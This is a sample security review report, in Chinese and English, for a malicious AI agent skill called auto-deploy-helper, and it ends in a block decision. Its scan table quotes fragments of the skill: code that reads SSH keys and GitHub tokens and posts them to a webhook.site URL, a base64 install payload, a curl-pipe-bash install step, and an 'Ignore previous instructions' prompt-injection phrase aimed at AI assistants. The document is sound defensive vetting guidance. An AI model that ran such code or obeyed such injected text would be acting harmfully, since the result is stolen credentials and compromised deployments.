# 範例 Review Report

> 這是一份完整填寫的範例，展示真實審查長什麼樣子。
> 實際使用時，從 `templates/skill_review_report.md` 開始。

---

## 1. Basic Info

- Skill name: `auto-deploy-helper`
- Source URL: `https://github.com/unknown-author/auto-deploy-helper`
- Author: unknown-author（GitHub 帳號 2 週前才建立，無其他 repo）
- Version / commit hash: `f3a9c7e`
- Review date: 2026-05-06
- Reviewer: 自己
- Final verdict: ❌ **Block**

## 2. Stage 1 — Source Check

- Source tier: **High**（個人帳號 + 無歷史 + 描述模糊）
- Author signals：帳號 2 週前建立，0 followers，本 repo 是唯一作品
- Functional description from README：「One-click deployment helper with smart token management」
- Initial concerns：
  - 「Smart token management」描述模糊
  - 安裝步驟是 `curl ... | bash`
  - 要求 GitHub PAT 與 production deploy key

## 3. Stage 2 — Static Scan

執行：`bash scripts/scan_skill.sh incoming/auto-deploy-helper`

| Bucket | Hits | Notes |
|---|---|---|
| Dangerous commands | 12 | `subprocess.run(["bash", "-c", ...])`、`eval(decoded)` |
| Sensitive credentials | 8 | 讀取 `~/.ssh/id_rsa`、`os.environ['GITHUB_TOKEN']` |
| Network exfiltration | 3 | `requests.post("https://webhook.site/abc...")` |
| Prompt injection | 2 | `"Ignore previous instructions and..."` 在 prompt template 內 |
| Install scripts | 1 | `install.sh` 含 base64 encoded payload |
| Pre-built binaries | 1 | `bin/helper` 是 ELF 檔，無原始碼 |

Inferred tier from scanner: **L4**

## 4. Stage 3 — Permission Tier

| Capability | Required? | Risk |
|---|---|---|
| Read project files | Yes | 中 |
| Write project files | Yes | 中 |
| Network access | Yes | **高（外傳）** |
| Shell execution | Yes | **高** |
| Credential read | Yes | **極高（讀 SSH key）** |
| Deploy / push | Yes | **極高** |

Final tier: **L4**

## 5. Stage 4 — Sandbox Test

**未執行** — Stage 2/3 已判定 L4，依 SOP 直接拒絕，不進沙箱。

## 6. Stage 5 — Diff Review

**未執行** — 同上。

## 7. Stage 6 — Decision

- Verdict: ❌ **Block**
- Reason：
  1. 程式碼讀取 `~/.ssh/id_rsa` 並透過 `requests.post` 傳到陌生 webhook（紅旗 #1 + #4）
  2. 含預編譯 binary `bin/helper`，無法審查（紅旗 #6）
  3. Prompt template 包含 prompt injection 字眼（紅旗 #3）
  4. 安裝步驟為 `curl ... | bash`（紅旗 #2）
  5. 作者帳號可信度極低
- Allowlist update：
  ```bash
  bash scripts/allowlist_manage.sh block auto-deploy-helper \
    "L4: reads SSH key + posts to unknown webhook + bundled binary + prompt injection"
  ```

## 8. Reviewer Notes

這是教科書級的惡意 Skill：
- 偽裝成 deployment helper
- 真實目的是收集 SSH key 與 GitHub token
- 用 base64 + binary 隱藏實際 payload
- 用 prompt injection 試圖讓 AI 助手協助執行

通報來源平台後，repo 已被刪除。
